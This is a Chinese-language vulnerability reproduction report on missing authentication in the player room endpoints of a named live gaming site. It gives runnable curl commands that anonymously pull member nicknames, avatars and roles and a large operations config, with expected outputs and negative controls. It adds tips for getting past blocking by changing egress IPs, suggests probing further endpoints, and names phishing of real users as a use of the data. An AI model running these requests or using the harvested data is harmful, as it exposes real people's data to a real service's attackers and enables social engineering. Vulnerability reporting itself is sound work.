# game.poppnmtm.xyz 玩家端 room/* 接口鉴权缺失（成员枚举 + 运营配置泄露）

## 前置条件
- 目标可达：https://<TARGET>（Cloudflare 前置，偶发 520，需重试）
- 不需要任何账号、Cookie、Authorization、X-Session-Id
- 明文 JSON 直打即可（本站虽有 ECDH handshake + JWE 加密会话机制，但这两个接口不走该门）

## 复现

```bash
T=https://game.poppnmtm.xyz
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'

# 1) 匿名读全量成员（id/name/avatar/role）
curl -sS --http1.1 -H "Accept: application/json" -H "User-Agent: $UA" \
  "$T/api/v1/player/room/members" | tee members_unauth.json | head -c 400

# 2) 匿名读房间运营配置（公告/客服话术/佣金返水开关/apk 下载地址）
curl -sS --http1.1 -H "Accept: application/json" -H "User-Agent: $UA" \
  "$T/api/v1/player/room/chat-config" -o chatcfg.json -w '%{http_code} %{size_download}\n'

# 3) 负控（证明是鉴权缺失，不是公开白名单）
curl -sS --http1.1 -H "Accept: application/json" -H "User-Agent: $UA" \
  "$T/api/v1/player/user/profile"
curl -sS --http1.1 -H "Accept: application/json" -H "User-Agent: $UA" \
  "$T/api/v1/room/members"
```

## 判据
- 步骤 1 → `200`，`{"code":0,"data":{"list":[{"id":"<uuid>","name":"<昵称>","avatar":"https://<cdn>/...","role":"robot"|"user"},...],"total":171},"msg":"success"}`；实测量级 23111 字节 / 171 条。
- 步骤 2 → `200`，102276 字节，`{"code":0,"data":{"announcement":"...","agent_commission_enabled":false,"agent_enabled":true,"apk_url":"https://.../api/v1/public/appdl/...",...},"msg":"success"}`。
- 步骤 3 → `200` 但 body 为 `{"error":"session_expired","detail":"missing X-Session-Id","hint":"POST /auth/handshake to refresh"}`。同样的前缀、同样的无认证条件下被拒 ⇒ 步骤 1/2 是漏校验。

## 失败时的常见原因
- 520/522/524：Cloudflare 前缀抖动，重试或换时间窗；不是接口消失。
- 401/403：出口 IP 被风控或走了错误线路（部分线路会挂统一鉴权前置），换出口/重试。
- 404：目标换了租户或改前缀；用前台 JS bundle 里的 `/api/v1/player/room/` 字符串重新取路径清单。
- 返回 `code` 非 0 / 空 list：房间维度参数缺失，该实例可能要求 room_code（从 /api/public/room-info 取有效房号后加 query 参数）。

## 危害与延伸
- 成员身份枚举：`role=robot` 可识别机器人，`role=user` 的真实昵称+头像可做社工/钓鱼话术投放。
- 运营配置泄露：客服预设话术、佣金与返水开关、apk 下载地址，暴露业务规则与运营策略，也给出下载/分发面。
- 同前缀 `/api/v1/player/*` 建议做同类批量对照：无 session 直接打只读接口，能出业务数据的即为同类漏鉴权。
